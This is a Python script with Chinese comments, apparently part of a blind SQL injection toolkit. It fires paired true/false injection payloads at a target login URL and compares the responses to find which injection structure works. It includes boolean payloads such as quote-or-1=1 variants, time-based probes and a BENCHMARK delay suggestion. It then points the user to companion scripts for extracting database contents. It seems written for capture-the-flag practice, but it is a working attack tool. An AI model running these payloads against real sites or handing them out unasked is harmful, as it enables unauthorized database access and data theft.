#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
showdiff.py —— 把几种 payload 的响应原文并排打出来，让你亲眼看到差异

为什么需要它：
    "能不能盲注"不取决于 payload 长得对不对，而取决于
    **恒真和恒假时服务器回的东西有没有区别**。
    这个工具就是把这个区别直接摆出来给你看，不用猜。

用法：
    python showdiff.py --url "http://T/login?username=111*&password=111" --base 111

输出长这样：
    [1] 111' or (1=1)#          200  39 字节   Login success
    [1] 111' or (1=2)#          200  39 字节   Login success     <- 一样，不能用
    [3] 111' and (1=1) or (1=2)# 200 39 字节   Login success
    [3] 111' and (1=2) or (1=2)# 200 38 字节   Login failed      <- 不一样，能用
"""
import argparse
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    import bool_blind as bb
except ImportError:
    sys.exit("[!] 找不到 bool_blind.py，请把两个文件放同一目录")


def log(msg=""):
    sys.stdout.write(str(msg) + "\n")
    sys.stdout.flush()


def plan(base):
    """返回 [(标题, 恒真 payload, 恒假 payload), ...]"""
    b = base
    return [
        ("① 你验证过的那种：or + 假条件",
         "%s' or (1=1)#" % b, "%s' or (1=2)#" % b),
        ("② or + not（很多人以为等价，其实常常不行）",
         "%s' or (1=1)#" % b, "%s' or not (1=1)#" % b),
        ("③ AND（要求原值真实存在）",
         "%s' AND (1=1)#" % b, "%s' AND (1=2)#" % b),
        ("④ 万能形状：条件决定有没有行",
         "%s' and (1=1) or (1=2)#" % b, "%s' and (1=2) or (1=2)#" % b),
        ("⑤ 数字型",
         "%s and (1=1)" % b, "%s and (1=2)" % b),
        ("⑥ 原值换成明显不存在的账号",
         "xxx' or (1=1)#", "xxx' or (1=2)#"),
    ]


def lite_args(base_url, base_val):
    """搭一个最小的参数对象，用来问 bool_blind 要"真正在用的"时间探针。"""
    return bb.parse_args([
        "--url", base_url, "--preset", "gt-id", "--param", "username",
        "--inject", "replace", "--expr", "ascii(substr(database(),{i},1))>{c}",
        "--quiet",
    ])


def main(argv=None):
    p = argparse.ArgumentParser(description="并排显示不同 payload 的响应原文")
    p.add_argument("--url", required=True,
                   help="目标 URL，用 * 标注入点（payload 会整体替换 * 处的值）")
    p.add_argument("--base", default="111", help="你原本输入的用户名 / 参数值")
    p.add_argument("--method", default="GET", type=str.upper, choices=["GET", "POST"])
    p.add_argument("--param", default="username")
    p.add_argument("--inject", default="replace",
                   choices=["replace", "append", "cookie", "header"])
    p.add_argument("--post-data", default="")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--proxy", default=None)
    p.add_argument("--full", action="store_true", help="打印完整响应体（很长时用）")
    p.add_argument("-H", "--header", action="append", default=[])
    p.add_argument("-b", "--cookie", action="append", default=[])
    a = p.parse_args(argv)

    bb.setup_console()

    if a.url.count("*") != 1:
        log("[!] --url 里必须正好有一个 *（payload 会整体替换它）")
        log("    例：http://T/login?username=*&password=111")
        return 1

    bb_argv = ["--url", a.url, "--method", a.method, "--param", a.param,
               "--inject", a.inject, "--preset", "plain",
               "--timeout", str(a.timeout),
               "--expr", "ascii(substr(database(),{i},1))>{c}", "--quiet"]
    if a.post_data:
        bb_argv += ["--post-data", a.post_data]
    if a.proxy:
        bb_argv += ["--proxy", a.proxy]
    for h in a.header:
        bb_argv += ["-H", h]
    for c in a.cookie:
        bb_argv += ["-b", c]
    args = bb.parse_args(bb_argv)
    engine = bb.RequestEngine(args)

    if a.inject == "append":
        log("[!] 提示：--inject append 会把 payload 追加到 URL 里已有的值后面，")
        log("    而本工具的 payload 里已经带了原值 %r，会变成 %s%s'，导致结果全假。"
            % (a.base, a.base, a.base))
        log("    所以这里已自动改用 replace 模式。")
        log("")
        args.inject = "replace"

    log("=" * 76)
    log(" 响应并排对比")
    log("=" * 76)
    log("目标: %s %s" % (a.method, a.url))
    log("原值: %s" % a.base)
    log("")
    log("下面每一组都发两次：一次恒真、一次恒假。")
    log("两组响应的【长度】或【内容】只要有区别，这个结构就能用来盲注。")
    log("")

    usable = []
    groups = list(plan(a.base))
    # 时间盲注那组直接从 bool_blind 取，保证和抽取阶段用的一致
    t_probe, f_probe = bb.make_time_probes(lite_args(a.url, a.base))
    groups.append(("⑦ 时间盲注探针（页面可能一样，看耗时）", t_probe, f_probe))
    for title, tp, fp in groups:
        log("-" * 76)
        log(title)
        log("-" * 76)
        rows = []
        for label, payload in (("恒真", tp), ("恒假", fp)):
            try:
                url, data, headers, cookies = engine.build_request(payload)
                t0 = time.time()
                status, text = engine._once(url, data, headers, cookies)
                with engine.lock:
                    engine.count += 1
                body = text.strip().replace("\r", "").replace("\n", " ")
                if not a.full and len(body) > 90:
                    body = body[:90] + " ..."
                rows.append((label, payload, status, len(text), body,
                             (time.time() - t0) * 1000))
            except Exception as e:  # noqa: BLE001
                rows.append((label, payload, "ERR", 0, str(e), 0))
        for label, payload, status, ln, body, ms in rows:
            log("  %s  %-32s %-5s %5s 字节 %5.0fms  %s"
                % (label, payload, status, ln, ms, body))
        same_len = rows[0][3] == rows[1][3]
        same_body = rows[0][4] == rows[1][4]
        failed = rows[0][2] == "ERR" or rows[1][2] == "ERR"
        gap = (rows[0][5] - rows[1][5]) / 1000.0
        if failed:
            verdict = ("⚠️ 请求失败（超时/被断开）→ 加大 --timeout，或确认目标在线；"
                       "这一组结果不可信")
        elif not same_len:
            verdict = "✅ 有区别（长度不同）→ 这个结构能用"
            usable.append(title)
        elif not same_body:
            verdict = "✅ 有区别（长度相同但内容不同）→ 这个结构能用"
            usable.append(title)
        elif gap >= 1.0:
            verdict = ("✅ 有区别（页面一样，但耗时差 %.2fs）→ 这是时间盲注，能用" % gap)
            usable.append(title)
        else:
            verdict = "❌ 完全一样 → 这个结构对这题没用"
        log("  判定: %s" % verdict)
        log("")

    log("=" * 76)
    if usable:
        log("[结论] 能用的结构：")
        for t in usable:
            log("   ✅ %s" % t)
        log("")
        log("下一步：拿能用的那个结构去抽数据。")
        log("  * ② 和 ③ 可以直接用 2_extract.bat（它就是这两种结构）")
        log("  * ④ 万能形状请用 diag.py 打印出来的带 --true-payload 的完整命令")
    else:
        log("[结论] 这些结构都区分不出来 —— 现在抽数据必然是乱码。")
        log("")
        log("按顺序做这三件事：")
        log("")
        log("  1) 核对 --base：必须是你在那个输入框里原本填的值（当前 %r）。" % a.base)
        log("")
        log("  2) 核对 * 的位置：只放在你能控制的参数上，")
        log("     URL 推荐写成 ?username=*&password=xxx（把原来的值删掉）。")
        log("")
        log("  3) 如果页面永远一模一样，而且延时探针也不睡：")
        log("     * 这题可能不是盲注（例如 UNION 注入直接回显数据）——不在本工具范围")
        log("     * 也可能 SLEEP 被过滤，换延时函数试试：")
        log("       python diag.py --url \"%s\" --base %s --time-probe \"BENCHMARK(5000000,MD5(1))\"" % (a.url, a.base))
        log("")
        log("手册：SQLi_Guide.md 第 2 章（排查流程）、第 3.5 章（时间盲注）")
    log("")
    log("请求统计: 共 %d 个请求" % engine.count)
    log("=" * 76)
    return 0 if usable else 2


if __name__ == "__main__":
    sys.exit(main())
